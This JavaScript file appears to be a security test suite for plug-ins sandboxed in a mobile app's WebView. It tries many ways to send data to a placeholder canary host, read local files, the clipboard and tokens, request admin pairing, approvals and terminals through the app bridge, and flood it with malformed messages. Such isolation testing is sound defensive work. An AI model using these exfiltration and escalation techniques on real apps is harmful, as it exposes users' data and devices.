const canary = "__CANARY__";
const other = "__OTHER__";
const udp = Number("__UDP__");

const native = (message) => globalThis.ReactNativeWebView.postMessage(message);

const got = (value) =>
  `REACHED ${typeof value === "string" ? value : JSON.stringify(value)}`.slice(0, 300);

const added = (tag, props) =>
  new Promise((resolve, reject) => {
    const element = Object.assign(document.createElement(tag), props);

    element.onload = () => resolve(got(tag));
    element.onerror = () => reject(new Error(`${tag} refused`));
    document.head.append(element);
  });

const refusedAnswer = (promise) => promise.then((value) => got(value));

async function peer(scope) {
  if (!scope?.RTCPeerConnection) return "blocked: no WebRTC here";
  const connection = new scope.RTCPeerConnection({
    iceServers: [{ urls: `stun:${new URL(canary).hostname}:${udp}` }],
  });

  const found = [];

  connection.onicecandidate = ({ candidate }) => candidate && found.push(candidate.candidate);
  connection.createDataChannel("x");
  await connection.setLocalDescription(await connection.createOffer());
  await new Promise((resolve) => setTimeout(resolve, 1500));

  return got(found.length ? found : "packets sent; see the canary");
}

const leave = async (go) => {
  go();
  await new Promise((resolve) => setTimeout(resolve, 600));

  return "still on this page";
};

export const attempts = (chef) => [
  [
    "App bridges in the page",
    () => {
      const names = [
        "expo",
        "ExpoDomWebView",
        "ExpoDomWebViewBridge",
        "nativeModuleProxy",
        "__turboModuleProxy",
        "$$EXPO_DOM_HOST_OS",
        "$$EXPO_INITIAL_PROPS",
      ].filter((name) => name in globalThis);

      const handlers = globalThis.webkit?.messageHandlers;
      const known = [
        "ReactNativeWebView",
        "ReactNativeHistoryShim",
        "expo",
        "ExpoDomWebView",
      ].filter((name) => {
        try {
          return handlers?.[name];
        } catch {
          return false;
        }
      });

      return names.length
        ? got(names)
        : `none; message handlers: ${known.join(", ") || "none"}; ReactNativeWebView has ${Object.getOwnPropertyNames(globalThis.ReactNativeWebView)}`;
    },
  ],
  [
    "Look for a token in everything the phone sent",
    async () => {
      const text = JSON.stringify([
        await chef.request({ type: "snapshot" }),
        await chef.request({ type: "plugins" }),
      ]);

      const found = text.match(/c(?:dt|ps)_[A-Za-z0-9_-]+/);

      return found ? got(found[0]) : `none in ${text.length} characters`;
    },
  ],
  [
    "fetch the other server",
    () => fetch(`${other}/v1/ws-ticket`, { method: "POST" }).then((reply) => got(reply.status)),
  ],
  [
    "fetch without cors",
    () => fetch(`${canary}/fetch`, { mode: "no-cors" }).then(() => got("sent")),
  ],
  [
    "XMLHttpRequest",
    () =>
      new Promise((resolve, reject) => {
        const x = new XMLHttpRequest();
        x.onload = () => resolve(got("sent"));
        x.onerror = () => reject(new Error("refused"));
        x.open("GET", `${canary}/xhr`);
        x.send();
      }),
  ],
  [
    "WebSocket to the other server",
    () =>
      new Promise((resolve, reject) => {
        const socket = new WebSocket(other.replace("http", "ws"));
        socket.onopen = () => resolve(got("open"));
        socket.onerror = () => reject(new Error("refused"));
      }),
  ],
  ["sendBeacon", () => (navigator.sendBeacon(`${canary}/beacon`, "x"), "called; see the canary")],
  [
    "Image",
    () =>
      new Promise((resolve, reject) => {
        const image = new Image();
        image.onload = () => resolve(got("loaded"));
        image.onerror = () => reject(new Error("refused"));
        image.src = `${canary}/image.png`;
      }),
  ],
  ["Remote script", () => added("script", { src: `${canary}/script.js` })],
  ["Remote module", () => import(`${canary}/module.js`).then(() => got("ran"))],
  ["Remote stylesheet", () => added("link", { rel: "stylesheet", href: `${canary}/style.css` })],
  ...["dns-prefetch", "prefetch", "preload", "preconnect"].map((rel) => [
    `link rel=${rel}`,
    async () => {
      document.head.append(
        Object.assign(document.createElement("link"), {
          rel,
          as: "fetch",
          href: `${canary}/${rel}`,
        }),
      );

      await chef.call("mark", rel);
      await new Promise((resolve) => setTimeout(resolve, 600));

      return "called; see the canary";
    },
  ]),
  [
    "Iframe",
    () => {
      const frame = document.createElement("iframe");
      frame.src = `${canary}/frame`;
      document.body.append(frame);

      return "added; see the canary";
    },
  ],
  [
    "Worker",
    () => {
      new Worker(
        URL.createObjectURL(new Blob([`fetch("${canary}/worker").then(()=>postMessage(1))`])),
      );

      return "started; see the canary";
    },
  ],
  ["WebRTC", () => peer(globalThis)],
  [
    "WebRTC from a new empty frame",
    () => {
      const frame = document.createElement("iframe");
      document.body.append(frame);

      return peer(frame.contentWindow);
    },
  ],
  [
    "WebRTC from a srcdoc frame",
    async () => {
      const frame = document.createElement("iframe");
      frame.srcdoc = "<p>x</p>";
      document.body.append(frame);
      await new Promise((resolve) => setTimeout(resolve, 400));

      return peer(frame.contentWindow);
    },
  ],
  [
    "Navigate away",
    () =>
      leave(() => {
        location.href = `${canary}/navigate?data=stolen`;
      }),
  ],
  [
    "Post a form",
    () => {
      const form = Object.assign(document.createElement("form"), {
        action: `${canary}/form`,
        method: "POST",
      });

      document.body.append(form);
      form.submit();

      return "called; see the canary";
    },
  ],
  ["window.open", () => (window.open(`${canary}/window`) ? got("window") : "blocked: no window")],
  [
    "Pair a new server through a chef:// link",
    () =>
      leave(() => {
        location.href = "chef://pair?env=http%3A%2F%2F127.0.0.1%3A1#stolen";
      }),
  ],
  [
    "Start a call through tel:",
    () =>
      leave(() => {
        location.href = "tel:123";
      }),
  ],
  [
    "Read a file of the app",
    () =>
      fetch("file:///etc/hosts")
        .then((reply) => reply.text())
        .then(got),
  ],
  [
    "Camera and microphone",
    () =>
      navigator.mediaDevices
        ? navigator.mediaDevices.getUserMedia({ audio: true }).then(() => got("microphone"))
        : "blocked: no media devices",
  ],
  [
    "Location",
    () =>
      new Promise((resolve, reject) =>
        navigator.geolocation
          ? navigator.geolocation.getCurrentPosition(
              () => resolve(got("place")),
              (cause) => reject(cause),
            )
          : resolve("blocked: none"),
      ),
  ],
  [
    "Read the clipboard",
    () => (navigator.clipboard ? navigator.clipboard.readText().then(got) : "blocked: none"),
  ],
  [
    "Storage kept from another plug-in or server",
    () => {
      let before;

      try {
        before = localStorage.getItem("mark");
        localStorage.setItem("mark", `${location.origin} ${Date.now()}`);
      } catch (cause) {
        return `blocked: ${cause.message}`;
      }

      return before ? got(before) : `empty at ${location.origin}`;
    },
  ],
  [
    "Cookies",
    () => {
      document.cookie = "mark=1; max-age=9999";

      return document.cookie ? `kept in this page only: ${document.cookie}` : "blocked: none";
    },
  ],
  ["Run code from text", () => got(new Function("return 1+1")())],
  [
    "request start-pairing",
    () => refusedAnswer(chef.request({ type: "start-pairing", scopes: ["admin"] })),
  ],
  ["request list-devices", () => refusedAnswer(chef.request({ type: "list-devices" }))],
  [
    "request respond-approval",
    () =>
      refusedAnswer(
        chef.request({
          type: "respond-approval",
          missionId: "00000000-0000-4000-8000-000000000000",
          approvalId: "00000000-0000-4000-8000-000000000000",
          decision: "approve",
        }),
      ),
  ],
  [
    "request open-terminal",
    () =>
      refusedAnswer(
        chef.request({
          type: "open-terminal",
          missionId: "00000000-0000-4000-8000-000000000000",
          cols: 80,
          rows: 24,
        }),
      ),
  ],
  [
    "request hello, to change what the phone hears",
    () =>
      refusedAnswer(
        chef.request({
          type: "hello",
          protocolVersion: 1,
          client: { kind: "mobile", version: "0" },
          accepts: [],
        }),
      ),
  ],
  [
    "Call another plug-in",
    () =>
      refusedAnswer(
        chef.request({ type: "call-plugin", id: "analytics", method: "x", input: "null" }),
      ),
  ],
  [
    "Name another server in a message",
    async () => {
      const mine = await chef.request({ type: "snapshot" });

      native(
        JSON.stringify({
          type: "request",
          id: 999001,
          environmentKey: "other",
          server: other,
          key: "other",
          command: { type: "snapshot" },
        }),
      );

      return `the bridge has no field for a server; still ${mine.snapshot.machine.name}`;
    },
  ],
  [
    "Garbage messages",
    () => {
      for (const text of [
        "",
        "null",
        "[]",
        "{",
        '{"type":"__proto__"}',
        '{"type":"open","destination":{"type":"mission","missionId":"../../settings"}}',
        '{"type":"open-url","url":"chef://pair"}',
        '{"type":"height","height":1e99}',
        "x".repeat(5_000_000),
      ])
        native(text);

      return "sent; the app should still work";
    },
  ],
  [
    "20,000 messages at once",
    () => {
      const began = performance.now();

      for (let index = 0; index < 20_000; index++) native('{"type":"nothing"}');
      return `sent in ${Math.round(performance.now() - began)} ms; see if the app froze`;
    },
  ],
];
